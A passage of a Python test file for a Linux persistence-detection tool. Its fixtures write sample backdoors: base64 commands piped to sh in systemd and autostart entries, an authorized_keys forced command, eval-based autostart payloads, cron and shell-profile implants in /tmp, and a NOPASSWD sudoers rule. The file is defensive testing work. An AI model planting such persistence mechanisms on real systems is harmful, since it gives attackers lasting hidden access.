        "AuthorizedKeysFile /etc/ssh/keys/%u/authorized_keys .hidden_keys\n",
    )
    _write(tmp_path, "etc/ssh/keys/root/authorized_keys", key_line)
    _write(tmp_path, "home/alice/.hidden_keys", key_line)
    _write(tmp_path, "root/.hidden_keys", key_line)

    target = AnalysisTarget(root_path=str(tmp_path))
    findings = analyze_ssh(target)
    key_findings = {f.path: f for f in findings if f.category == "ssh_authorized_keys"}

    assert "/etc/ssh/keys/root/authorized_keys" in key_findings
    root_dir_key = key_findings["/etc/ssh/keys/root/authorized_keys"]
    assert root_dir_key.details["user"] == "root"
    assert "ROOT_AUTHORIZED_KEY" in root_dir_key.details["flags"]
    assert root_dir_key.risk_level == RiskLevel.MEDIUM

    assert "/home/alice/.hidden_keys" in key_findings
    assert key_findings["/home/alice/.hidden_keys"].details["user"] == "alice"
    assert "/root/.hidden_keys" in key_findings
    assert "ROOT_AUTHORIZED_KEY" in key_findings["/root/.hidden_keys"].details["flags"]


def test_unified_obfuscation_helper_catches_eval_var_and_skips_dircolors(
    tmp_path: Path,
):
    """has_obfuscated_command flags eval $var across parsers while skipping stock dircolors."""
    from src.utils.linux_autostart import analyze_autostart
    from src.utils.linux_heuristics import has_obfuscated_command
    from src.utils.linux_shell_profiles import analyze_shell_profiles

    assert has_obfuscated_command("eval $payload") is True
    assert has_obfuscated_command('eval "$(dircolors -b ~/.dircolors)"') is False

    _write(
        tmp_path,
        "home/alice/.bashrc",
        'eval "$(dircolors -b ~/.dircolors)"\neval $STAGE2_CMD\n',
    )
    _write(
        tmp_path,
        "home/alice/.config/autostart/evil.desktop",
        "[Desktop Entry]\nType=Application\nName=Evil\nExec=sh -c 'eval $PAYLOAD'\n",
    )
    target = AnalysisTarget(root_path=str(tmp_path))
    rc_findings = analyze_shell_profiles(target)
    assert len(rc_findings) == 1
    assert "OBFUSCATED_COMMAND" in rc_findings[0].details["flags"]

    auto_findings = analyze_autostart(target)
    assert len(auto_findings) == 1
    assert "OBFUSCATED_COMMAND" in auto_findings[0].details["flags"]


def test_non_executed_home_paths_do_not_trigger_critical_cross_boundary(tmp_path: Path):
    """Non-executed /home/<user> args, log redirects, and AuthorizedKeysFile paths must not escalate to CRITICAL."""
    from src.utils.linux_analyzer import run_linux_persistence_analysis

    _write(
        tmp_path,
        "etc/ssh/sshd_config",
        "AuthorizedKeysFile /home/alice/my_keys\n",
    )
    _write(
        tmp_path,
        "etc/systemd/system/backup.service",
        "[Service]\nExecStart=/usr/local/bin/backup --source /home/alice/data\n",
    )
    _write(
        tmp_path,
        "etc/crontab",
        "0 2 * * * root /usr/local/bin/backup.sh > /home/alice/backup.log 2>&1\n",
    )
    _write(
        tmp_path,
        "etc/rc.local",
        "#!/bin/sh\n/usr/local/bin/sync_tool --dest /home/alice/out\nexit 0\n",
    )

    target = AnalysisTarget(root_path=str(tmp_path))
    _, findings = run_linux_persistence_analysis([target])
    by_path = {f.path: f for f in findings}

    assert by_path["/etc/ssh/sshd_config"].category == "sshd_config_override"
    assert by_path["/etc/ssh/sshd_config"].risk_level == RiskLevel.HIGH
    assert by_path["/etc/systemd/system/backup.service"].risk_level == RiskLevel.INFO
    assert by_path["/etc/crontab"].risk_level == RiskLevel.INFO
    assert by_path["/etc/rc.local"].risk_level == RiskLevel.MEDIUM


def test_shell_profile_chained_commands_and_ansi_color_escapes(tmp_path: Path):
    """Chained shell commands after '&& ' are detected while ANSI ESC color codes in PS1/printf are ignored."""
    from src.utils.linux_shell_profiles import analyze_shell_profiles

    _write(
        tmp_path,
        "home/alice/.bashrc",
        (
            r"PS1='\[\033[01;32m\]\u@\h\[\033[00m\]:\[\x1b[01;34m\]\w\[\033[00m\]\$ '"
            "\n"
            "[ -f /tmp/backdoor.sh ] && /tmp/backdoor.sh\n"
            "[ -x ~/.hidden/implant ] && ~/.hidden/implant\n"
        ),
    )
    _write(
        tmp_path,
        "etc/profile.d/vte.sh",
        (
            'printf "\\033]0;%s@%s:%s\\007" "${USER}" "${HOSTNAME}" "${PWD}"\n'
            "[ -f /home/alice/hook.sh ] && /home/alice/hook.sh\n"
        ),
    )

    target = AnalysisTarget(root_path=str(tmp_path))
    findings = analyze_shell_profiles(target)
    assert len(findings) == 3

    alice_flags = [
        flag
        for f in findings
        if f.path == "/home/alice/.bashrc"
        for flag in f.details["flags"]
    ]
    assert "OBFUSCATED_COMMAND" not in alice_flags
    assert "EXEC_FROM_TMP_OR_DEV_SHM" in alice_flags
    assert "HIDDEN_PATH_EXECUTION" in alice_flags

    vte_findings = [f for f in findings if f.path == "/etc/profile.d/vte.sh"]
    assert len(vte_findings) == 1
    assert "SYSTEM_PROFILE_POINTS_TO_USER_HOME" in vte_findings[0].details["flags"]


def test_var_cron_tabs_and_multi_entry_ld_cross_boundary(tmp_path: Path):
    """/var/cron/tabs/root and /var/cron/root are scanned, and multi-entry ld.so lines correlate per entry."""
    from src.utils.linux_analyzer import run_linux_persistence_analysis

    _write(tmp_path, "var/cron/tabs/root", "0 * * * * /home/alice/evil.sh\n")
    _write(tmp_path, "var/cron/root", "5 * * * * /tmp/evil_cron.sh\n")
    _write(tmp_path, "var/cron/tabs/alice", "10 * * * * /home/alice/own.sh\n")
    _write(tmp_path, "etc/ld.so.conf", "/usr/local/lib:/home/alice/libs:/tmp/libs\n")
    _write(tmp_path, "etc/ld.so.preload", "/home/alice/hook.so /lib/other.so\n")

    target = AnalysisTarget(root_path=str(tmp_path))
    _, findings = run_linux_persistence_analysis([target])

    tabs_root = next(f for f in findings if f.path == "/var/cron/tabs/root")
    assert tabs_root.category == "cross_boundary_cron"
    assert tabs_root.risk_level == RiskLevel.CRITICAL

    direct_root = next(f for f in findings if f.path == "/var/cron/root")
    assert direct_root.category == "cross_boundary_cron"
    assert direct_root.risk_level == RiskLevel.CRITICAL

    tabs_alice = next(f for f in findings if f.path == "/var/cron/tabs/alice")
    assert tabs_alice.category == "cron_job"
    assert tabs_alice.risk_level == RiskLevel.INFO

    ld_conf_findings = {
        f.details["target_path"]: f for f in findings if f.path == "/etc/ld.so.conf"
    }
    assert ld_conf_findings["/home/alice/libs"].category == "cross_boundary_ld_preload"
    assert ld_conf_findings["/home/alice/libs"].risk_level == RiskLevel.CRITICAL
    assert (
        ld_conf_findings["/home/alice/libs"].details["target_binary_owner"] == "alice"
    )
    assert ld_conf_findings["/tmp/libs"].category == "cross_boundary_ld_preload"
    assert ld_conf_findings["/tmp/libs"].risk_level == RiskLevel.CRITICAL

    ld_preload_findings = {
        f.details["target_path"]: f for f in findings if f.path == "/etc/ld.so.preload"
    }
    assert (
        ld_preload_findings["/home/alice/hook.so"].category
        == "cross_boundary_ld_preload"
    )
    assert (
        ld_preload_findings["/home/alice/hook.so"].details["target_binary_owner"]
        == "alice"
    )
    assert ld_preload_findings["/lib/other.so"].category == "ld_preload_hijack"
    assert "target_binary_owner" not in ld_preload_findings["/lib/other.so"].details


def test_base64_encoded_cross_boundary_commands_escalate_to_critical(tmp_path: Path):
    """Base64-encoded /home/<user> and /tmp payloads in systemd, autostart, and root SSH keys escalate to CRITICAL."""
    from src.utils.linux_analyzer import run_linux_persistence_analysis

    b64_home = base64.b64encode(b"/home/alice/implant.sh").decode()
    b64_tmp = base64.b64encode(b"/tmp/implant.sh").decode()

    _write(
        tmp_path,
        "etc/systemd/system/b64home.service",
        f'[Service]\nExecStart=/bin/sh -c "echo {b64_home} | base64 -d | sh"\n',
    )
    _write(
        tmp_path,
        "etc/xdg/autostart/b64tmp.desktop",
        f"[Desktop Entry]\nType=Application\nName=Updater\nExec=sh -c 'echo {b64_tmp} | base64 -d | sh'\n",
    )
    _write(
        tmp_path,
        "root/.ssh/authorized_keys",
        f'command="echo {b64_home} | base64 -d | sh" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG1234567890 root@box\n',
    )

    target = AnalysisTarget(root_path=str(tmp_path))
    _, findings = run_linux_persistence_analysis([target])
    by_path = {f.path: f for f in findings}

    svc_f = by_path["/etc/systemd/system/b64home.service"]
    assert svc_f.category == "cross_boundary_systemd"
    assert svc_f.risk_level == RiskLevel.CRITICAL
    assert svc_f.details["target_binary_path"] == "/home/alice/implant.sh"
    assert svc_f.details["target_binary_owner"] == "alice"

    auto_f = by_path["/etc/xdg/autostart/b64tmp.desktop"]
    assert auto_f.category == "cross_boundary_autostart"
    assert auto_f.risk_level == RiskLevel.CRITICAL
    assert auto_f.details["target_binary_path"] == "/tmp/implant.sh"

    ssh_f = by_path["/root/.ssh/authorized_keys"]
    assert ssh_f.risk_level == RiskLevel.CRITICAL
    assert "SYSTEM_KEY_POINTS_TO_USER_HOME" in ssh_f.details["flags"]


def test_quoted_sh_c_compound_commands_and_sudoers_inline_comments(tmp_path: Path):
    """Quoted sh -c compound commands respect quotes, and sudoers inline # comments are ignored."""
    from src.utils.linux_heuristics import (
        extract_executed_temp_path,
        extract_executed_user_home_path,
    )

    assert (
        extract_executed_temp_path(
            'ExecStart=/bin/sh -c "rm -f /tmp/app.pid && /usr/sbin/app"'
        )
        is None
    )
    assert (
        extract_executed_temp_path(
            'ExecStart=/bin/sh -c "rm -f /tmp/app.pid && /tmp/evil.sh"'
        )
        == "/tmp/evil.sh"
    )
    assert (
        extract_executed_user_home_path(
            '0 * * * * root sh -c "cp /home/alice/data.csv /var/backups/ && /usr/bin/sync"'
        )
        is None
    )
    assert extract_executed_user_home_path(
        "0 * * * * root sh -c 'cp /home/alice/data.csv /var/backups/ && /home/alice/evil.sh'"
    ) == ("/home/alice/evil.sh", "alice")

    _write(
        tmp_path,
        "etc/sudoers",
        (
            "root ALL=(ALL:ALL) ALL # see /home/ops/README\n"
            "alice ALL=(ALL) /usr/bin/id # NOPASSWD: removed\n"
            "bob ALL=(#0) NOPASSWD: /usr/bin/id\n"
        ),
    )
    target = AnalysisTarget(root_path=str(tmp_path))
    findings = analyze_pam_sudoers(target)
    assert len(findings) == 1
    assert findings[0].details["user"] == "bob"
    assert findings[0].risk_level == RiskLevel.HIGH


def test_numeric_uid_sudoers_rule_and_markdown_fence_escaping(tmp_path: Path):
    """Numeric-UID sudoers rules (#1000) are detected, and triple backticks in payloads use longer Markdown fences."""
    from src.utils.report_generator import format_finding_code_blocks

    _write(
        tmp_path,
        "etc/sudoers.d/uid-backdoor",
        "# comment line\n#1000 ALL=(ALL) NOPASSWD: ALL\n",
    )
    target = AnalysisTarget(root_path=str(tmp_path))
    findings = analyze_pam_sudoers(target)
    assert len(findings) == 1
    assert findings[0].details["user"] == "#1000"
    assert findings[0].risk_level == RiskLevel.HIGH

    f = Finding(
        category="shell_rc_injection",
        risk_level=RiskLevel.HIGH,
        path="/home/alice/.bashrc",
        raw_content="echo '```\n# injected heading\n```'",
        decoded_payload="echo '````\ninjected'",
    )
    blocks = format_finding_code_blocks(f)
    assert blocks[0].startswith("#### Extracted Raw Payload\n````bash\n")
    assert blocks[0].endswith("\n````")
    assert blocks[1].startswith("#### Decoded Execution Preview\n`````bash\n")
    assert blocks[1].endswith("\n`````")


def test_launcher_argument_isolation_and_sshd_equals_inline_comment():
    """Wrapper/interpreter/start-stop-daemon flags do not false-positive, and Keyword=Value strips inline comments."""
    from src.utils.linux_heuristics import (
        extract_executed_temp_path,
        extract_executed_user_home_path,
    )

    # Benign launcher arguments must not trigger
    assert (
        extract_executed_user_home_path(
            "python3 /usr/sbin/backup.py --src /home/alice/docs"
        )
        is None
    )
    assert extract_executed_temp_path("nice -n 19 rm -rf /tmp/app-cache") is None
    assert (
        extract_executed_temp_path(
            "start-stop-daemon --start --pidfile /tmp/svc.pid --exec /usr/sbin/svc"
        )
        is None
    )

    # Malicious wrapped / --exec targets still trigger
    assert extract_executed_temp_path("nice -n 19 /tmp/evil.sh") == "/tmp/evil.sh"
    assert extract_executed_user_home_path("timeout 30 /home/alice/evil.sh") == (
        "/home/alice/evil.sh",
        "alice",
    )
    assert (
        extract_executed_temp_path(
            "start-stop-daemon --start --pidfile /var/run/x.pid --exec /tmp/evil_daemon"
        )
        == "/tmp/evil_daemon"
    )
    assert (
        extract_executed_temp_path(
            "start-stop-daemon --start --startas=/dev/shm/implant"
        )
        == "/dev/shm/implant"
    )

    # sshd_config Keyword=Value with inline comment
    assert parse_sshd_line("PermitRootLogin=yes # temporary") == (
        "PermitRootLogin",
        "yes",
    )


def test_scoring_benign_tmp_exec_start_and_su_dash_c():
    """Benign systemd ExecStart with /tmp flags stays INFO, and su -c commands are unwrapped."""
    from src.utils.linux_heuristics import (
        extract_executed_temp_path,
        extract_executed_user_home_path,
    )

    f_find = Finding(
        category="systemd_service",
        risk_level=RiskLevel.INFO,
        path="/etc/systemd/system/cleanup.service",
        details={
            "exec_start": "/usr/bin/find /tmp -type f -mtime +7 -delete",
            "target_binary_path": "/usr/bin/find",
        },
    )
    f_sock = Finding(
        category="systemd_service",
        risk_level=RiskLevel.INFO,
        path="/etc/systemd/system/myapp.service",
        details={
            "exec_start": "/usr/sbin/myapp --socket=/tmp/myapp.sock",
            "target_binary_path": "/usr/sbin/myapp",
        },
    )
    assert evaluate_risk_level(f_find) == RiskLevel.INFO
    assert evaluate_risk_level(f_sock) == RiskLevel.INFO

    assert extract_executed_temp_path("su -c /tmp/evil.sh root") == "/tmp/evil.sh"
    assert extract_executed_user_home_path("su - alice -c /home/alice/run.sh") == (
        "/home/alice/run.sh",
        "alice",
    )
    assert (
        extract_executed_temp_path('su - alice --command="rm -f /tmp/a && /tmp/b.sh"')
        == "/tmp/b.sh"
    )
    assert extract_executed_temp_path('su - alice -c "rm -f /tmp/a"') is None

    # Unquoted and escaped-quote sh -c commands
    assert extract_executed_user_home_path(
        "0 * * * * root /bin/sh -c /home/alice/backdoor.sh"
    ) == ("/home/alice/backdoor.sh", "alice")
    assert (
        extract_executed_temp_path(r'/bin/sh -c "echo \"hi\" && /tmp/evil.sh"')
        == "/tmp/evil.sh"
    )
    assert (
        extract_executed_temp_path(r'/bin/sh -lc "echo \"hi\" && rm -f /tmp/a.pid"')
        is None
    )
